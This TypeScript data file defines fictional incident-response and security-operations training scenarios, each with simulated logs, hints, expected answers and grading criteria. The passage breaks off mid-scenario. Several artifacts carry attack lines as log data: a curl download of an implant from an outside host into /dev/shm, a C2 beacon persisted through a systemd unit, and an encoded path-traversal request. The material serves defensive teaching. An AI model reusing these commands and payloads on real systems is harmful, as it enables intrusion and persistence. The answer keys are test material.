import type { DomainSeedBlueprint } from './seedPoolBlueprintsA';

export const DOMAIN_SEED_BLUEPRINTS_B: readonly DomainSeedBlueprint[] = [
  {
    code: 'IRF',
    domain: 'Incident Response and Digital Forensics',
    environment: 'Linux Application Host & systemd Persistence Triage',
    titles: {
      Easy: 'Unauthorized SSH Authorized_Keys Persistence and Cron Reverse Beacon on Web Host',
      Medium: 'Systemd Timer Persistence and Masqueraded `/dev/shm` ELF Beacon Following Webshell Upload',
      Hard: 'Linux Live Forensics: Correlating Web Upload RCE, `/dev/shm` Memory Execution, and Systemd Persistence',
      Expert: 'Multi-Host Intrusion Timeline Reconstruction Across Webshell Entry, Credential Harvesting, and Systemd Timer Persistence',
    },
    severityByDifficulty: { Easy: 'High', Medium: 'High', Hard: 'High', Expert: 'Critical' },
    briefing:
      'Fictional training scenario: EDR behavioral monitoring on portal server PORTAL-APP-03 (10.160.12.30) alerted on outbound TCP/8443 beacons every 5 minutes to external host 198.51.100.233 executed under service user `www-svc`.',
    objective:
      'Correlate the Linux process, systemd, and web access artifacts on PORTAL-APP-03 to reconstruct the initial access vector, persistence mechanism, and C2 execution path, and specify forensically sound containment and remediation.',
    coreArtifacts: [
      {
        label: 'PORTAL-APP-03 Nginx Access & Upload Log (10.160.12.30)',
        category: 'Web Server Log',
        formatHint: 'syslog',
        content: [
          '2026-12-04T02:11:04Z 198.51.100.232 "POST /api/v1/avatar-upload HTTP/1.1" 201 184 "saved=/var/www/portal/uploads/avatar_cmd.jsp"',
          '2026-12-04T02:11:19Z 198.51.100.232 "GET /uploads/avatar_cmd.jsp?op=bootstrap HTTP/1.1" 200 62',
          '# Note: /var/www/portal/uploads/ lacked noexec/script-handler disablement in Nginx/Tomcat routing.',
        ].join('\n'),
      },
      {
        label: 'PORTAL-APP-03 Process Tree & User Systemd Unit',
        category: 'Linux Host Forensics',
        formatHint: 'config',
        content: [
          'UID        PID  PPID  CMD',
          'www-svc   4912     1  /dev/shm/.dbus-cache --connect 198.51.100.233:8443',
          '# /home/www-svc/.config/systemd/user/dbus-refresh.service (triggered every 5m by dbus-refresh.timer):',
          '[Service]',
          'ExecStart=/dev/shm/.dbus-cache --connect 198.51.100.233:8443',
          '# File hash sha256=9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08',
        ].join('\n'),
      },
    ],
    extraArtifacts: [
      {
        label: 'PORTAL-APP-03 Outbound Socket & Mount Table',
        category: 'Linux Network & FS State',
        formatHint: 'syslog',
        content: [
          '$ ss -tunp | grep 4912',
          'tcp   ESTAB  0  0  10.160.12.30:49812  198.51.100.233:8443  users:((".dbus-cache",pid=4912,fd=3))',
          '$ findmnt /dev/shm',
          'TARGET    SOURCE  FSTYPE  OPTIONS',
          '/dev/shm  tmpfs   tmpfs   rw,nosuid,nodev   # Note: mounted WITHOUT noexec!',
        ].join('\n'),
      },
      {
        label: 'PORTAL-APP-03 Auditd Execve Trail',
        category: 'Linux Auditd Log',
        formatHint: 'syslog',
        content: [
          '2026-12-04T02:11:19Z PORTAL-APP-03 auditd[610]: uid=www-svc exe="/usr/bin/curl" cmd="curl -fsSL http://198.51.100.233:8080/agent.bin -o /dev/shm/.dbus-cache"',
          '2026-12-04T02:11:21Z PORTAL-APP-03 auditd[610]: uid=www-svc exe="/usr/bin/systemctl" cmd="systemctl --user enable --now dbus-refresh.timer"',
        ].join('\n'),
      },
      {
        label: 'Internal East-West Firewall Denied Log',
        category: 'Firewall Log',
        formatHint: 'syslog',
        content: [
          '2026-12-04T02:16:02Z FW-APP-01 %FW-4-DENY: proto=TCP src=10.160.12.30:51204 dst=10.160.20.10:22 action=DROP',
          '# Confirms internal SSH lateral movement from PORTAL-APP-03 was blocked by east-west host firewalling.',
        ].join('\n'),
      },
      {
        label: 'App Environment Variables Exposure Check',
        category: 'Host Triage Notes',
        formatHint: 'config',
        content: [
          '/proc/4912/environ readable by www-svc included DB_APP_USER=portal_rw and DB_HOST=10.160.20.10:5432.',
          'PostgreSQL credential rotation required during containment.',
        ].join('\n'),
      },
    ],
    topology: {
      summary: 'External hosts 198.51.100.232/233 interacting with DMZ app server PORTAL-APP-03 (10.160.12.30) ahead of DB 10.160.20.10.',
      nodes: [
        { id: 'extUp', label: 'External Host 198.51.100.232', type: 'cloud', ipOrCidr: '198.51.100.232', zone: 'Internet', evidenceIds: ['ev-1'] },
        { id: 'extC2', label: 'External Host 198.51.100.233', type: 'cloud', ipOrCidr: '198.51.100.233', zone: 'Internet', evidenceIds: ['ev-2'] },
        { id: 'app3', label: 'PORTAL-APP-03', type: 'server', ipOrCidr: '10.160.12.30', zone: 'App Tier', evidenceIds: ['ev-1', 'ev-2'] },
        { id: 'db1', label: 'PORTAL-DB-01', type: 'server', ipOrCidr: '10.160.20.10', zone: 'Data Tier', evidenceIds: ['ev-1'] },
      ],
      links: [
        { from: 'extUp', to: 'app3', label: 'HTTPS Upload', protocol: 'TCP/443' },
        { from: 'app3', to: 'extC2', label: 'Beacon Egress', protocol: 'TCP/8443' },
        { from: 'app3', to: 'db1', label: 'App DB Link', protocol: 'TCP/5432' },
      ],
    },
    hints: [
      'Correlate the 02:11:04Z HTTP upload on `/api/v1/avatar-upload` with the process running under `www-svc`.',
      'Identify both the memory-backed payload (`/dev/shm/.dbus-cache` communicating with `198.51.100.233:8443`) and the user-level systemd timer persistence (`dbus-refresh.timer` / `dbus-refresh.service`).',
      'Isolate PORTAL-APP-03 at the network layer BEFORE powering off (preserving volatile `/dev/shm` and RAM evidence), block 198.51.100.232/233, rebuild from clean golden image with non-executable upload storage + `/dev/shm` `noexec` + egress filtering, and rotate `portal_rw` secrets.',
    ],
    expectedAnswer:
      'Initial access occurred at 02:11:04Z when `198.51.100.232` uploaded an executable JSP webshell (`avatar_cmd.jsp`) via unrestricted `/api/v1/avatar-upload` into a web-executable directory (`/var/www/portal/uploads/`) and triggered `?op=bootstrap`. Under `www-svc`, this staged masqueraded ELF binary `/dev/shm/.dbus-cache` (exploiting `/dev/shm` mounted without `noexec`) and established persistence via user systemd unit `~/.config/systemd/user/dbus-refresh.service` (`dbus-refresh.timer`) beaconing every 5 minutes to `198.51.100.233:8443`. Network-isolate `PORTAL-APP-03` (`10.160.12.30`) without rebooting so volatile `/dev/shm`, `/proc/4912`, and RAM artifacts are captured first, block `198.51.100.232` and `198.51.100.233` at the perimeter, rotate exposed `www-svc` / `portal_rw` database credentials, rebuild `PORTAL-APP-03` from a clean golden image, enforce strict file-type/content validation plus off-webroot non-executable upload storage, mount `/dev/shm` and `/tmp` with `noexec`, and enforce default-deny outbound egress.',
    evaluationCriteria: [
      'Reconstruct the complete kill chain: unrestricted JSP upload (`avatar_cmd.jsp` from `198.51.100.232`) -> staging `/dev/shm/.dbus-cache` -> user systemd timer persistence (`dbus-refresh.service`/`.timer`) beaconing to `198.51.100.233:8443`.',
      'Emphasize forensically sound containment: network-quarantining `10.160.12.30` and capturing volatile memory/`/dev/shm` artifacts BEFORE rebooting or wiping tmpfs.',
      'Specify comprehensive eradication and hardening: clean rebuild, rotating exposed application/DB secrets, non-executable off-webroot upload handling with strict allowlisting, `noexec` on `/dev/shm`, and outbound egress filtering.',
    ],
    incidentSummary:
      'External actor `198.51.100.232` uploaded JSP webshell `avatar_cmd.jsp` to `PORTAL-APP-03` (`10.160.12.30`), dropping ELF implant `/dev/shm/.dbus-cache` persisted via user systemd unit `dbus-refresh.timer` to beacon outbound to `198.51.100.233:8443`.',
    rootCause:
      'The `/api/v1/avatar-upload` endpoint allowed arbitrary `.jsp` extensions to be written directly inside an executable webroot path (`/var/www/portal/uploads/`), while `/dev/shm` lacked the `noexec` mount option and `PORTAL-APP-03` permitted unrestricted outbound TCP egress (`8080`/`8443`) to the internet.',
    primaryFinding1:
      'Logs `198.51.100.232` uploading `/var/www/portal/uploads/avatar_cmd.jsp` (HTTP 201) and invoking `/uploads/avatar_cmd.jsp?op=bootstrap` 15 seconds later.',
    primaryConclusion1:
      'Establishes the exact initial access vector and remote code execution trigger.',
    primaryFinding2:
      'Shows PID 4912 (`/dev/shm/.dbus-cache --connect 198.51.100.233:8443`) running as `www-svc` and persisted via `~/.config/systemd/user/dbus-refresh.service`.',
    primaryConclusion2:
      'Identifies both the active C2 implant in volatile shared memory and its user-level systemd persistence mechanism.',
    extraFinding3:
      'Confirms `/dev/shm` is mounted `rw,nosuid,nodev` (missing `noexec`) and reveals `portal_rw` database credentials accessible in `/proc/4912/environ`.',
    extraConclusion3:
      'Explains why tmpfs execution succeeded and proves application database credentials must be rotated during containment.',
    containmentSteps: [
      'Quarantine `PORTAL-APP-03` (`10.160.12.30`) at the switch/firewall and block `198.51.100.232` and `198.51.100.233` WITHOUT powering off the VM first, preserving volatile `/dev/shm/.dbus-cache` and `/proc/4912` memory for forensic acquisition.',
      'Immediately rotate `portal_rw` database credentials on `10.160.20.10` and any API secrets accessible to `www-svc`.',
    ],
    remediationSteps: [
      'Rebuild `PORTAL-APP-03` from a verified clean golden image rather than attempting manual file cleanup alone.',
      'Store user uploads outside the executable webroot (or in object storage) with randomized filenames, strict magic-byte/MIME validation, and web-server script execution disabled on upload paths.',
      'Mount `/dev/shm`, `/tmp`, and `/var/tmp` with `noexec,nosuid,nodev`, disable lingering user systemd timers for service accounts, and enforce default-deny outbound firewall egress on app servers.',
    ],
    recoverySteps: [
      'Deploy the patched upload service onto the rebuilt host with rotated `portal_rw` credentials and audit PostgreSQL query logs on `10.160.20.10` for unauthorized reads during the exposure window.',
    ],
    verificationSteps: [
      'Test uploading a `.jsp` file to `/api/v1/avatar-upload` and confirm HTTP 415/400 rejection and non-executable storage headers.',
      'Verify `findmnt /dev/shm` includes `noexec` and outbound TCP/8443 test connections from `10.160.12.30` to arbitrary internet IPs are blocked.',
    ],
    keyTakeaways: [
      'Rebooting a compromised Linux server prematurely destroys `/dev/shm` tmpfs implants and live process memory; always network-isolate and capture volatile forensics first.',
      'User-writable upload directories must never execute server-side scripts, and service-tier servers require default-deny outbound egress controls.',
    ],
    cybersecurityConcepts: ['Linux Volatile Memory Forensics', 'Webshell Upload RCE', 'Systemd User Timer Persistence'],
  },
  {
    code: 'SIEM',
    domain: 'Security Logging, Syslog and SIEM',
    environment: 'Centralized Enterprise Syslog Collector & SIEM Pipeline (rsyslog / Splunk)',
    titles: {
      Easy: 'Unauthenticated UDP/514 Syslog Ingestion Allowing Spoofed Log Injection into SIEM',
      Medium: 'Timezone Offset Normalization Drift Breaking Cross-Tier Intrusion Correlation Rules',
      Hard: 'SIEM Blind Spot: UDP Syslog Spoofing Flood, Ring-Buffer Drop, and Unsynchronized NTP Timestamps',
      Expert: 'Multi-Source SIEM Evasion Investigation: Unauthenticated UDP/514 Log Forgery Masking Privilege Escalation During NTP Skew',
    },
    severityByDifficulty: { Easy: 'Medium', Medium: 'High', Hard: 'High', Expert: 'Critical' },
    briefing:
      'Fictional training scenario: SOC analysts noticed 12,000 fake `%SEC_LOGIN-4-LOGIN_FAILED` alerts attributed to core firewall `FW-CORE-01` (10.10.1.1) flooding SIEM forwarder `SYSLOG-COLLECT-01` (10.10.90.10) over UDP/514 while a real privilege escalation on jump server `JUMP-02` (10.10.60.22) failed to trigger its 5-minute SIEM correlation rule.',
    objective:
      'Analyze the syslog collector configuration and raw packet/event timestamps to explain how the fake `FW-CORE-01` alerts were injected and why the `JUMP-02` SIEM correlation rule missed the intrusion, then define logging hardening controls.',
    coreArtifacts: [
      {
        label: 'SYSLOG-COLLECT-01 rsyslog.conf & Socket Telemetry (10.10.90.10)',
        category: 'Syslog Collector Config',
        formatHint: 'config',
        content: [
          'module(load="imudp")',
          'input(type="imudp" port="514")',
          '# Trusts raw RFC3164 HOSTNAME header field without sender IP verification or mTLS (RFC 5425 TCP/6514 not configured)',
          '$ActionQueueType LinkedList',
          '$ActionQueueSize 5000',
          '# Netstat / capture on SYSLOG-COLLECT-01:',
          '# 12,400 UDP/514 datagrams with payload "<132>Dec  5 04:10:02 FW-CORE-01 %SEC_LOGIN-4-LOGIN_FAILED..." arrived from workstation IP 10.30.44.19!',
        ].join('\n'),
      },
      {
        label: 'SIEM Raw Event Timestamps (JUMP-02 vs Domain Controller)',
        category: 'SIEM Event Correlation Log',
        formatHint: 'syslog',
        content: [
          'index=sec_auth _indextime=2026-12-05T04:12:10Z host=DC-PROD-01 (10.10.5.10, NTP=SYNCED_UTC) event_time=2026-12-05T04:12:09Z msg="Kerberos TGT issued user=svc_deploy src=10.10.60.22"',
          'index=sec_linux _indextime=2026-12-05T04:12:18Z host=JUMP-02 (10.10.60.22, chronyd=STOPPED, local_tz=EST_NO_OFFSET) event_time=2026-12-04T23:12:17Z msg="sudo: svc_deploy -> root COMMAND=/bin/bash"',
          '# SIEM correlation rule requires |event_time(DC) - event_time(JUMP-02)| <= 300s; computed delta was 18,008s (5 hours) -> 0 alerts fired!',
        ].join('\n'),
      },
    ],
    extraArtifacts: [
      {
        label: 'SYSLOG-COLLECT-01 Queue Drop Counter Log',
        category: 'Collector Health Log',
        formatHint: 'syslog',
        content: [
          '2026-12-05T04:10:45Z SYSLOG-COLLECT-01 rsyslogd-pstats: main Q: size=5000 enqueued=19420 full=3180 discarded.full=3180',
          '# UDP flood from 10.30.44.19 overflowed the 5,000-message in-memory queue, dropping 3,180 legitimate UDP syslog events.',
        ].join('\n'),
      },
      {
        label: 'JUMP-02 Chrony & Locale Audit (10.10.60.22)',
        category: 'Linux System State',
        formatHint: 'config',
        content: [
          '$ timedatectl status',
          '               Local time: Fri 2026-12-04 23:15:00 EST',
          '           Universal time: Sat 2026-12-05 04:15:00 UTC',
          'System clock synchronized: no (chronyd.service inactive; rsyslog legacy RFC3164 template omits numeric timezone offset -05:00)',
        ].join('\n'),
      },
      {
        label: 'FW-CORE-01 Local Buffer Verification (10.10.1.1)',
        category: 'Firewall Console Log',
        formatHint: 'syslog',
        content: [
          'FW-CORE-01# show logging | include LOGIN_FAILED',
          '# 0 login failures on FW-CORE-01; confirms all 12,400 SIEM events for FW-CORE-01 were forged over UDP/514 by 10.30.44.19.',
        ].join('\n'),
      },
      {
        label: 'Internal VLAN ACL Audit toward Management Logging Subnet',
        category: 'Switch ACL Config',
        formatHint: 'config',
        content: [
          'ip access-list extended ACL-TO-SIEM-MGMT',
          ' 10 permit udp any host 10.10.90.10 eq 514',
          ' 20 permit tcp any host 10.10.90.10 eq 6514',
          '# User workstation VLAN 30 (10.30.44.0/24) was permitted to send raw UDP/514 directly to SYSLOG-COLLECT-01.',
        ].join('\n'),
      },
    ],
    topology: {
      summary: 'Workstation 10.30.44.19, JUMP-02 (10.10.60.22), and FW-CORE-01 (10.10.1.1) forwarding logs to SYSLOG-COLLECT-01 (10.10.90.10).',
      nodes: [
        { id: 'ws19', label: 'Workstation 10.30.44.19', type: 'endpoint', ipOrCidr: '10.30.44.19', zone: 'User VLAN 30', evidenceIds: ['ev-1'] },
        { id: 'jump2', label: 'JUMP-02', type: 'server', ipOrCidr: '10.10.60.22', zone: 'Mgmt Zone', evidenceIds: ['ev-2'] },
        { id: 'fw1', label: 'FW-CORE-01', type: 'firewall', ipOrCidr: '10.10.1.1', zone: 'Core Edge', evidenceIds: ['ev-1'] },
        { id: 'siem1', label: 'SYSLOG-COLLECT-01', type: 'server', ipOrCidr: '10.10.90.10', zone: 'SOC Logging', evidenceIds: ['ev-1', 'ev-2'] },
      ],
      links: [
        { from: 'ws19', to: 'siem1', label: 'Spoofed UDP/514', protocol: 'UDP/514' },
        { from: 'fw1', to: 'siem1', label: 'Syslog Stream', protocol: 'UDP/514' },
        { from: 'jump2', to: 'siem1', label: 'EST Unsynced Log', protocol: 'Syslog' },
      ],
    },
    hints: [
      'Examine how `SYSLOG-COLLECT-01` validates syslog sender identities on UDP/514 and who actually sent the 12,400 `FW-CORE-01` datagrams.',
      'Compare `event_time` vs `_indextime` on `DC-PROD-01` (UTC) and `JUMP-02` (EST without timezone offset / `chronyd` stopped) to see why the 300-second correlation window missed the `sudo` escalation.',
      'Isolate `10.30.44.19` and investigate `svc_deploy` on `JUMP-02`, migrate syslog to mTLS RFC 5425 (`TCP/6514`) restricted to management subnets with `$fromhost-ip` recording + disk-assisted queues, and enforce UTC/RFC 5424 ISO-8601 timestamps with authenticated NTP (`chronyd`).',
    ],
    expectedAnswer:
      'Two logging architecture failures occurred simultaneously: (1) `SYSLOG-COLLECT-01` (`10.10.90.10`) ingested unauthenticated cleartext `UDP/514` reachable from user VLANs (`10.30.44.19`) and trusted the raw RFC 3164 `HOSTNAME` string (`FW-CORE-01`) with a small 5,000-entry memory queue, allowing `10.30.44.19` to inject 12,400 forged `FW-CORE-01` alerts and cause queue drops; and (2) `JUMP-02` (`10.10.60.22`) had `chronyd` stopped and emitted legacy RFC 3164 timestamps in local `EST` without a timezone offset (`23:12:17` interpreted as UTC), creating a 5-hour (`18,008s`) timestamp skew against UTC `DC-PROD-01` logs that broke the 300-second SIEM correlation window during `svc_deploy -> root` escalation. Immediately investigate/quarantine `10.30.44.19` and `JUMP-02` (`svc_deploy`), migrate syslog transport to mutual-TLS Syslog over TLS (RFC 5425 `TCP/6514`) restricted by ACL to authorized infrastructure management IPs, always record `$fromhost-ip` alongside claimed hostname with disk-assisted rsyslog queues, and enforce synchronized `chronyd` NTP plus UTC / RFC 5424 ISO-8601 timestamps with explicit timezone offsets across all hosts.',
    evaluationCriteria: [
      'Identify unauthenticated UDP/514 ingestion (reachable from user host `10.30.44.19` and trusting spoofed RFC 3164 `HOSTNAME` headers) plus in-memory queue overflow on `SYSLOG-COLLECT-01`.',
      'Identify the 5-hour (`18,008s`) timezone/NTP normalization failure on `JUMP-02` (`10.10.60.22` emitting offset-less EST timestamps with `chronyd` stopped) that evaded the 300-second SIEM correlation rule for `svc_deploy`.',
      'Specify complete remediation: investigating `10.30.44.19` and `JUMP-02`, enforcing RFC 5425 Syslog-over-TLS (`TCP/6514` with mTLS and management ACLs), logging `$fromhost-ip` + disk-assisted queues, and enforcing NTP (`chronyd`) + RFC 5424 UTC/ISO-8601 timestamps.',
    ],
    incidentSummary:
      'Host `10.30.44.19` flooded `SYSLOG-COLLECT-01` (`10.10.90.10`) with 12,400 forged UDP/514 `FW-CORE-01` alerts (dropping 3,180 queued events), while missing timezone offsets and inactive NTP on `JUMP-02` (`10.10.60.22`) created a 5-hour SIEM timestamp skew that hid `svc_deploy` root escalation.',
    rootCause:
      '`SYSLOG-COLLECT-01` accepted unauthenticated `UDP/514` packets from user subnets without verifying sender IP/certificate identity or backing its 5,000-slot memory queue with disk spooling, while `JUMP-02` ran with `chronyd` disabled and emitted legacy RFC 3164 local-time (`EST`) strings without numeric UTC offsets, causing SIEM ingestion to misparse `event_time` by 5 hours.',
    primaryFinding1:
      'Enables unauthenticated `imudp` on port `514` with a 5,000-message memory queue and records 12,400 forged `FW-CORE-01` packets arriving from `10.30.44.19`.',
    primaryConclusion1:
      'Explains how an endpoint on a user VLAN injected false firewall telemetry and induced SOC alert fatigue / queue drops.',
    primaryFinding2:
      'Shows `JUMP-02` (`10.10.60.22`) `_indextime=04:12:18Z` paired with `event_time=2026-12-04T23:12:17Z` (`EST` parsed as UTC), producing an 18,008-second delta against `DC-PROD-01`.',
    primaryConclusion2:
      'Proves why the 300-second SIEM correlation rule failed to link the Kerberos TGT and `sudo` root escalation.',
    extraFinding3:
      'Logs 3,180 `discarded.full` queue drops on `SYSLOG-COLLECT-01` and confirms `ACL-TO-SIEM-MGMT` allowed `udp any` to `10.10.90.10:514`.',
    extraConclusion3:
      'Demonstrates active log-loss denial-of-visibility enabled by missing network segmentation around the SIEM collector.',
    containmentSteps: [
      'Quarantine workstation `10.30.44.19` and audit active root sessions for `svc_deploy` on `JUMP-02` (`10.10.60.22`), rotating `svc_deploy` credentials immediately.',
      'Apply an immediate ACL on `ACL-TO-SIEM-MGMT` blocking user VLANs (`10.30.0.0/16`) from sending traffic to `10.10.90.10`.',
    ],
    remediationSteps: [
      'Migrate log forwarding to RFC 5425 Syslog over TLS (`TCP/6514`) with mutual X.509 authentication, preserve `$fromhost-ip` as an immutable SIEM metadata field, and configure disk-assisted rsyslog queues (`queue.type="LinkedList" queue.filename="fwdRule1"`).',
      'Standardize all servers and network devices on UTC and RFC 5424 ISO-8601 timestamps (including explicit numeric offsets) with `chronyd` NTP synchronization monitored via health alerts.',
      'Add a SIEM health correlation rule alerting whenever `|_indextime - event_time| > 120s` or when claimed `host` disagrees with `$fromhost-ip`.',
    ],
    recoverySteps: [
      'Backfill retrospective SIEM threat-hunting searches across `_indextime` (rather than skewed `event_time`) for `JUMP-02` and `svc_deploy` over the last 7 days.',
    ],
    verificationSteps: [
      'Attempt to send a spoofed UDP/514 packet from user VLAN 30 to `10.10.90.10` and verify network drop plus `UDP/514` listener decommission where replaced by `TCP/6514` mTLS.',
      'Trigger a test `sudo` event on `JUMP-02` and verify SIEM parses `event_time` within 1 second of `_indextime` in UTC.',
    ],
    keyTakeaways: [
      'Unauthenticated UDP/514 syslog allows trivial log forgery and queue-exhaustion blinding; security telemetry pipelines require mTLS (`TCP/6514`), management-VLAN ACLs, and `$fromhost-ip` binding.',
      'Time synchronization and explicit UTC/ISO-8601 timezone formatting are foundational security controls—a 5-hour timezone parse error silently blinds multi-source SIEM correlation.',
    ],
    cybersecurityConcepts: ['RFC 5425 Syslog over TLS', 'SIEM Timestamp & NTP Normalization', 'Log Forgery & Queue Resilience'],
  },
  {
    code: 'VPM',
    domain: 'Vulnerability and Patch Management',
    environment: 'Enterprise Vulnerability Management & DMZ Reverse-Proxy Fleet',
    titles: {
      Easy: 'False-Negative Authenticated Scan Missing Unpatched Custom Container Binary in DMZ',
      Medium: 'Unpatched Internet-Facing Reverse Proxy Exploited Due to Stale Asset Inventory Exclusion',
      Hard: 'Vulnerability Triage Prioritization Failure: Low-CVSS Internal Bug Patched Ahead of Exploited KEV Edge Proxy',
      Expert: 'Shadow DMZ Appliance Exclusion, Backported Package False-Positive Confusion, and Live Edge Exploit Mitigation',
    },
    severityByDifficulty: { Easy: 'High', Medium: 'High', Hard: 'High', Expert: 'Critical' },
    briefing:
      'Fictional training scenario: Fictional training scenario (simulated training CVE): Intrusion alerts fired on DMZ edge gateway `EDGE-PROXY-04` (203.0.113.74 / 172.16.70.14) after external host 198.51.100.155 exploited an unauthenticated HTTP/2 path-traversal RCE in `/opt/custom-envoy/bin/envoy` (`v1.29.1-custom`), even though weekly vulnerability reports marked the DMZ "100% compliant".',
    objective:
      'Examine the scanner configuration, package/binary inventory, and WAF/access logs to explain why `EDGE-PROXY-04` escaped vulnerability detection and remediation, and define an accurate risk-based remediation plan.',
    coreArtifacts: [
      {
        label: 'Vulnerability Scanner Scope & Check Config (SCAN-ENG-01)',
        category: 'Scanner Configuration',
        formatHint: 'config',
        content: [
          'scan_profile = "DMZ_WEEKLY_COMPLIANCE"',
          'target_cidrs = ["172.16.40.0/24"]   # Note: New DMZ subnet 172.16.70.0/24 (203.0.113.64/28) never added!',
          'detection_method = "dpkg_rpm_package_db_only"',
          'filesystem_binary_sbom_scan = false',
          'kev_epss_priority_override = false',
        ].join('\n'),
      },
      {
        label: 'EDGE-PROXY-04 Host Binary Audit & Exploit Log (172.16.70.14)',
        category: 'Host & Access Telemetry',
        formatHint: 'syslog',
        content: [
          '$ dpkg -l | grep envoy -> (no dpkg entry; installed manually via tarball in /opt/custom-envoy/bin/envoy v1.29.1-custom)',
          '2026-12-06T05:44:12Z EDGE-PROXY-04 envoy-access: src=198.51.100.155 ":path=/static/..%2f..%2fadmin/config_dump" status=200 bytes=48210',
          '# Simulated training CVE-2026-9904 (CVSS 9.8, actively exploited KEV equivalent): affects custom-envoy < 1.29.4; fixed in 1.29.4.',
        ].join('\n'),
      },
    ],
    extraArtifacts: [
      {
        label: 'Patch Backlog Prioritization Queue Export',
        category: 'Patch Management Table',
        formatHint: 'syslog',
        content: [
          'Ticket   Asset            Exposure       Issue                                      Scheduled_Window',
          'PAT-401  INT-PRINT-02     Internal-Only  Local CLI man-db minor bug (CVSS 7.1)      PATCHED_IMMEDIATELY',
          'PAT-419  EDGE-PROXY-04    Public-WAN     custom-envoy 1.29.1 upgrade to 1.29.4      DEFERRED_UNTRACKED_TARBALL',
        ].join('\n'),
      },
      {
        label: 'EDGE-PROXY-04 Configuration Dump Impact Check',
        category: 'Security Triage Log',
        formatHint: 'syslog',
        content: [
          '2026-12-06T05:44:13Z triage-audit: Exposed /admin/config_dump response contained upstream mTLS private key path and static BasicAuth header "Authorization: Basic c3ZjX2VkZ2U6..." for internal API 10.70.10.20.',
          '2026-12-06T05:45:00Z triage-audit: Admin interface 127.0.0.1:9901 was reachable via normalized path traversal bug in v1.29.1-custom.',
        ].join('\n'),
      },
      {
        label: 'External Attack Surface Discovery Diff',
        category: 'ASM Telemetry',
        formatHint: 'json',
        content: JSON.stringify(
          {
            publicSubnet: '203.0.113.64/28',
            mappedInternalDmz: '172.16.70.0/24',
            provisionedBy: 'terraform-edge-expansion-q4',
            registeredInCmdbScanner: false,
            activePublicListeners: ['203.0.113.74:443'],
          },
          null,
          2
        ),
      },
      {
        label: 'Envoy Standby Node Readiness Check (EDGE-PROXY-05)',
        category: 'Operations Telemetry',
        formatHint: 'syslog',
        content: [
          '2026-12-06T05:46:00Z ha-monitor: EDGE-PROXY-05 (172.16.70.15) health=READY active_conns=0 capacity_headroom=100%',
          '2026-12-06T05:46:01Z ha-monitor: Standby HA pair member ready to absorb full ingress traffic during rolling upgrade to packaged envoy 1.29.4.',
        ].join('\n'),
      },
    ],
    topology: {
      summary: 'External host 198.51.100.155 hitting untracked DMZ proxy EDGE-PROXY-04 (203.0.113.74 / 172.16.70.14) while SCAN-ENG-01 scans only 172.16.40.0/24.',
      nodes: [
        { id: 'ext', label: 'External Host 198.51.100.155', type: 'cloud', ipOrCidr: '198.51.100.155', zone: 'Internet', evidenceIds: ['ev-2'] },
        { id: 'px4', label: 'EDGE-PROXY-04', type: 'server', ipOrCidr: '172.16.70.14', zone: 'DMZ 172.16.70.0/24', evidenceIds: ['ev-2'] },
        { id: 'scan1', label: 'SCAN-ENG-01', type: 'server', ipOrCidr: '10.10.80.10', zone: 'SecOps Mgmt', evidenceIds: ['ev-1'] },
        { id: 'api1', label: 'INTERNAL-API-01', type: 'server', ipOrCidr: '10.70.10.20', zone: 'Internal App', evidenceIds: ['ev-2'] },
      ],
      links: [
        { from: 'ext', to: 'px4', label: 'NAT 203.0.113.74:443', protocol: 'HTTPS' },
        { from: 'px4', to: 'api1', label: 'Upstream Proxy', protocol: 'HTTPS' },
        { from: 'scan1', to: 'px4', label: 'Omitted From Scan CIDR', protocol: 'SSH/HTTPS' },
      ],
    },
    hints: [
      'Find the two separate reasons why `SCAN-ENG-01` reported "100% compliant" despite `EDGE-PROXY-04` running a vulnerable internet-facing proxy.',
      'Notice both the missing DMZ subnet (`172.16.70.0/24` / `203.0.113.64/28`) in `target_cidrs` AND `dpkg_rpm_package_db_only` missing manually unpacked `/opt/custom-envoy/bin/envoy` tarballs.',
      'Block `..%2f` traversal / `198.51.100.155` immediately, rotate secrets leaked in `/admin/config_dump`, perform a rolling HA upgrade to packaged `1.29.4`, onboard `172.16.70.0/24` + filesystem SBOM scanning, and prioritize KEV/EPSS internet-exposed assets.',
    ],
    expectedAnswer:
      '`EDGE-PROXY-04` (`172.16.70.14` / `203.0.113.74`) escaped vulnerability management for three reasons: (1) new DMZ subnet `172.16.70.0/24` (`203.0.113.64/28`) was never onboarded into `SCAN-ENG-01` `target_cidrs` (`172.16.40.0/24`); (2) `custom-envoy` (`v1.29.1-custom`) was unpacked manually as an `/opt` tarball invisible to `dpkg_rpm_package_db_only` checks (`filesystem_binary_sbom_scan = false`); and (3) patch prioritization lacked exposure/KEV/EPSS weighting, deferring an internet-facing edge proxy behind low-risk internal fixes. Immediately block encoded path-traversal patterns (`..%2f`) and `198.51.100.155` at the perimeter, drain traffic to patched standby `EDGE-PROXY-05` to upgrade `EDGE-PROXY-04` to signed OS-packaged Envoy `1.29.4` (disabling or restricting `/admin` socket exposure), rotate upstream credentials leaked via `/admin/config_dump` (`svc_edge` / mTLS keys for `10.70.10.20`), automate Terraform-to-scanner external ASM/CMDB subnet discovery (`172.16.70.0/24`), enable filesystem binary/SBOM scanning, and enforce KEV + EPSS + internet-exposure SLA prioritization.',
    evaluationCriteria: [
      'Identify both visibility blind spots: `172.16.70.0/24` (`203.0.113.64/28`) omitted from scanner `target_cidrs` AND `/opt/custom-envoy/bin/envoy` tarball installation invisible to `dpkg`-only package checks.',
      'Address live exploit impact from `198.51.100.155` accessing `/admin/config_dump`: immediate WAF/URI normalization block, rotating exposed upstream credentials/keys, and zero-downtime rolling HA upgrade to `1.29.4`.',
      'Specify programmatic process fixes: automated ASM/Terraform subnet sync to scanner scope, filesystem binary/SBOM scanning (banning untracked `/opt` tarballs), and KEV/EPSS/exposure-driven patch prioritization.',
    ],
    incidentSummary:
      'External host `198.51.100.155` exploited a path-traversal vulnerability in `/opt/custom-envoy/bin/envoy` (`v1.29.1-custom`) on `EDGE-PROXY-04` (`172.16.70.14` / `203.0.113.74`) to dump `/admin/config_dump`, after the host went unscanned due to an omitted DMZ subnet (`172.16.70.0/24`) and `dpkg`-only detection.',
    rootCause:
      'Terraform-provisioned DMZ subnet `172.16.70.0/24` (`203.0.113.64/28`) was never synced into `SCAN-ENG-01`, `envoy` was deployed as an unmanaged `/opt` tarball invisible to OS package-database scans, and patch triage failed to prioritize internet-exposed edge proxies using KEV/EPSS risk signals.',
    primaryFinding1:
      'Scans only `172.16.40.0/24` using `dpkg_rpm_package_db_only` with `filesystem_binary_sbom_scan = false` and `kev_epss_priority_override = false`.',
    primaryConclusion1:
